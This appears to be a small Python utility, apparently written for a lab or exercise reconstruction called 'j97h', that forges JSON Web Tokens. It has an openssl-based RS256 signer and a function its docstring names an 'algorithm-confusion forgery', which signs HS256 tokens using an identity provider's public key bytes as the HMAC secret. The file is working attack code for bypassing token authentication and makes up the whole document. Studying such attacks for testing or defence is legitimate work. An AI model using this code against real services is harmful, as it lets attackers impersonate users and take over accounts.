"""Minimal JWT forging for the j97h reconstruction. RS256 via openssl, HS256 via stdlib hmac.
No external deps."""
import base64, hashlib, hmac, json, subprocess, tempfile, os


def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()


def signing_input(header, payload):
    return (b64u(json.dumps(header, separators=(',', ':')).encode()) + '.' +
            b64u(json.dumps(payload, separators=(',', ':')).encode()))


def rs256(header, payload, priv_pem_path):
    si = signing_input({**header, 'alg': 'RS256'}, payload)
    p = subprocess.run(['openssl', 'dgst', '-sha256', '-sign', priv_pem_path],
                       input=si.encode(), capture_output=True)
    if p.returncode != 0:
        raise RuntimeError('openssl sign failed: ' + p.stderr.decode())
    return si + '.' + b64u(p.stdout)


def hs256_with_key(header, payload, hmac_key_bytes):
    """Algorithm-confusion forgery: HS256 whose HMAC secret is hmac_key_bytes (here the DER of the IdP public key)."""
    si = signing_input({**header, 'alg': 'HS256'}, payload)
    mac = hmac.new(hmac_key_bytes, si.encode(), hashlib.sha256).digest()
    return si + '.' + b64u(mac)
